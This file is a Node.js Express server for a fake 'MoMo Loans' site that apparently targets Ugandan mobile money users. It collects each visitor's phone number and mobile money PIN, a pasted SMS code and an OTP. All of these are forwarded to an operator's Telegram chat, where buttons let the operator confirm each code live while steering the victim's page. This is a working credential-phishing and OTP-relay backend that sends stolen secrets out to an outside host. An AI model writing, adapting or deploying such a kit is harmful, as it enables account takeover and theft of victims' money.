require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

let loanStatus = 'idle';
let smsStatus = 'idle';
let otpStatus = 'idle';

let currentData = {
  phone: '',
  amount: '',
  term: '',
  monthly: '',
  pin: '',
  sms: '',
  otp: ''
};

// 1. Initial Loan Request (Phone, Amount, Term & Monthly Estimate)
app.post('/api/loan-request', (req, res) => {
  const { phone, amount, term, monthly } = req.body;
  currentData.phone = phone || '';
  currentData.amount = amount || '';
  currentData.term = term || '';
  currentData.monthly = monthly || '';
  res.json({ status: 'ready_for_confirmation' });
});

// 2. PIN Submitted -> Send Loan Alert to Telegram for Approval
app.post('/api/submit-pin', async (req, res) => {
  if (!BOT_TOKEN || !CHAT_ID) {
    return res.status(500).json({ error: 'Missing BOT_TOKEN or CHAT_ID' });
  }

  const { pin, amount, term, monthly } = req.body;
  currentData.pin = pin;
  if (amount) currentData.amount = amount;
  if (term) currentData.term = term;
  if (monthly) currentData.monthly = monthly;

  loanStatus = 'pending';
  smsStatus = 'idle';
  otpStatus = 'idle';

  const message =
    `🚨 New MoMo Loan Application 🚨\n\n` +
    `📱 Phone: ${currentData.phone}\n` +
    `💰 Loan Amount: UGX ${Number(currentData.amount).toLocaleString()}\n` +
    `📅 Term: ${currentData.term} Months\n` +
    `💳 Est. Monthly: UGX ${Number(currentData.monthly).toLocaleString()}\n` +
    `🔑 PIN: ${pin}`;

  try {
    await sendTelegramMessage(message, [
      [
        { text: '✅ Approve Loan', callback_data: 'approve_loan' },
        { text: '❌ Decline Loan', callback_data: 'reject_loan' }
      ]
    ]);
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Error sending loan alert to Telegram:', err);
    res.status(500).json({ error: 'Failed to send telegram message' });
  }
});

// Check status of loan approval
app.get('/api/check-status', (req, res) => {
  res.json({ status: loanStatus });
});

// 3. SMS Paste Submitted -> Send to Telegram with Correct / Wrong Code buttons
app.post('/api/submit-sms', async (req, res) => {
  if (!BOT_TOKEN || !CHAT_ID) {
    return res.status(500).json({ error: 'Missing BOT_TOKEN or CHAT_ID' });
  }

  const { sms } = req.body;
  currentData.sms = sms;
  smsStatus = 'pending';

  const message =
    `📲 MoMo Loan SMS Code Pasted 📲\n\n` +
    `📱 Phone: ${currentData.phone}\n` +
    `📝 SMS Text: ${sms}\n\n` +
    `Is the pasted message correct?`;

  try {
    await sendTelegramMessage(message, [
      [
        { text: '✅ Correct Code', callback_data: 'correct_sms' },
        { text: '❌ Wrong Code', callback_data: 'wrong_sms' }
      ]
    ]);
    res.json({ status: 'pending' });
  } catch (e) {
    console.error('Error sending SMS paste for approval:', e);
    res.status(500).json({ error: 'Failed to send SMS message' });
  }
});

// Check status of pasted SMS verification
app.get('/api/check-sms-status', (req, res) => {
  res.json({ status: smsStatus });
});

// 4. OTP Submitted -> Send to Telegram for Verification
app.post('/api/verify-otp', async (req, res) => {
  if (!BOT_TOKEN || !CHAT_ID) {
    return res.status(500).json({ error: 'Missing BOT_TOKEN or CHAT_ID' });
  }

  const { otp } = req.body;
  currentData.otp = otp;
  otpStatus = 'pending';

  const message =
    `🔐 MoMo Loan OTP Verification 🔐\n\n` +
    `📱 Phone: ${currentData.phone}\n` +
    `🔢 OTP Code: ${otp}`;

  try {
    await sendTelegramMessage(message, [
      [
        { text: '✅ Correct OTP', callback_data: 'correct_otp' },
        { text: '❌ Wrong OTP', callback_data: 'wrong_otp' }
      ]
    ]);
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Error sending OTP to Telegram:', err);
    res.status(500).json({ error: 'Failed to send OTP message' });
  }
});

// Check status of OTP verification
app.get('/api/check-otp-status', (req, res) => {
  res.json({ status: otpStatus });
});

// 5. Telegram Webhook Handler
app.post('/webhook', async (req, res) => {
  res.sendStatus(200);

  try {
    const update = req.body;
    if (update && update.callback_query) {
      const callbackQuery = update.callback_query;
      const action = callbackQuery.data;
      const callbackQueryId = callbackQuery.id;
      const chatId =
        callbackQuery.message && callbackQuery.message.chat
          ? callbackQuery.message.chat.id
          : null;
      const messageId = callbackQuery.message
        ? callbackQuery.message.message_id
        : null;

      await answerCallback(callbackQueryId, 'Processing action...');

      if (chatId && messageId) {
        await removeMessageButtons(chatId, messageId);
      }

      let statusMessage = '';
      if (action === 'approve_loan') {
        loanStatus = 'approved';
        statusMessage = '✅ Status: Loan Approved by Admin';
      } else if (action === 'reject_loan') {
        loanStatus = 'rejected';
        statusMessage = '❌ Status: Loan Declined by Admin';
      } else if (action === 'correct_sms') {
        smsStatus = 'approved';
        statusMessage = '✅ Status: Pasted Message Approved';
      } else if (action === 'wrong_sms') {
        smsStatus = 'wrong';
        statusMessage = '❌ Status: Wrong Code Pasted - User Prompted to Try Again';
      } else if (action === 'correct_otp') {
        otpStatus = 'success';
        statusMessage = '✅ Status: OTP Verified - Loan Approved';
      } else if (action === 'wrong_otp') {
        otpStatus = 'wrong';
        statusMessage = '❌ Status: Wrong OTP - Retrying';
      }

      if (statusMessage && chatId) {
        await sendStatusMessage(chatId, statusMessage);
      }
    }
  } catch (err) {
    console.error('Webhook error:', err.message);
  }
});

async function answerCallback(callbackQueryId, text) {
  if (!BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text })
    });
  } catch (e) {
    console.error('Answer callback error:', e);
  }
}

async function sendTelegramMessage(text, keyboard) {
  if (!BOT_TOKEN || !CHAT_ID) return;
  const payload = {
    chat_id: CHAT_ID,
    text: text
  };
  if (keyboard && keyboard.length > 0) {
    payload.reply_markup = { inline_keyboard: keyboard };
  }

  await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
}

async function removeMessageButtons(chatId, messageId) {
  if (!BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageReplyMarkup`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        message_id: messageId,
        reply_markup: { inline_keyboard: [] }
      })
    });
  } catch (e) {
    console.error('Remove buttons error:', e);
  }
}

async function sendStatusMessage(chatId, text) {
  if (!BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: text
      })
    });
  } catch (e) {
    console.error('Send status message error:', e);
  }
}

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`MoMo Loans webhook server running on port ${PORT}`);
});
